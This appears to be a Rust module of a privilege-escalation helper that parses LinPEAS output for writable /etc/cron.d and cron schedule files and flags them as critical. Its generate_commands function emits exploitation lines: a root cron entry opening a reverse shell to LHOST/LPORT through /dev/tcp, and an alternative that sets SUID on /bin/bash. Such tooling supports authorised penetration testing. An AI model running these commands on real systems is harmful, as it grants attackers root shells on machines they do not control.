//! Detect writable /etc/cron.d/ and cron schedule directories from LinPEAS output.
//!
//! Files in /etc/cron.d/ are loaded directly by crond and executed as root.
//! Distinct from writable_cron (which detects scripts CALLED by cron jobs).

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn perm_cron_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"^([-dl][rwxsStT-]{9})\s+\d+\s+\S+\s+\S+\s+\S+.*?(/etc/cron[./][^\s]+)")
            .unwrap()
    })
}

fn bare_cron_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"^(/etc/cron(?:\.d|\.daily|\.weekly|\.monthly|\.hourly)/[^\s]+)$").unwrap()
    })
}

fn any_cron_d_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(/etc/cron(?:\.d|\.daily|\.weekly|\.monthly|\.hourly)/[^\s,;'"]+)"#).unwrap()
    })
}

fn is_writable_perm(perm_full: &str) -> bool {
    // perm_full is 10 chars including file type; group-write = index 5, other-write = index 8
    let b = perm_full.as_bytes();
    b.len() >= 10 && (b[5] == b'w' || b[8] == b'w')
}

pub fn parse_cron_d_section(section_text: &str) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();

    for line in section_text.lines() {
        let stripped = line.trim();
        if stripped.is_empty() {
            continue;
        }

        // ls -l line with permissions
        if let Some(m) = perm_cron_re().captures(stripped) {
            let perm_full = &m[1];
            let path = &m[2];
            if is_writable_perm(perm_full) && !paths.iter().any(|p| p == path) {
                paths.push(path.to_string());
            }
            continue;
        }

        // Bare path lines (LinPEAS sometimes lists just the path)
        if let Some(m) = bare_cron_re().captures(stripped) {
            let path = &m[1];
            if !paths.iter().any(|p| p == path) {
                paths.push(path.to_string());
            }
            continue;
        }

        // "Writable: /etc/cron.d/..." style lines
        if stripped.to_lowercase().contains("writable") || stripped.starts_with("/etc/cron") {
            for m in any_cron_d_re().captures_iter(stripped) {
                let path = m[1]
                    .trim_end_matches(['.', ',', ';', ':', '\'', '"'])
                    .to_string();
                if !paths.contains(&path) {
                    paths.push(path);
                }
            }
        }
    }

    paths
}

pub fn generate_commands(cron_path: &str) -> Vec<String> {
    vec![
        format!("echo '* * * * * root bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> {cron_path}"),
        "# Wait up to 60 seconds for cron to execute".to_string(),
        format!("# Or: echo '* * * * * root chmod +s /bin/bash' >> {cron_path}"),
        "# Wait 60s, then: /bin/bash -p".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_cron_d_section(section_text)
        .into_iter()
        .map(|cron_path| Finding {
            cron_path: Some(cron_path.clone()),
            severity: "CRITICAL".to_string(),
            ftype: "writable_cron_d".to_string(),
            description: Some(
                "world/group-writable cron schedule file — executed as root".to_string(),
            ),
            commands: generate_commands(&cron_path),
            ..Default::default()
        })
        .collect()
}
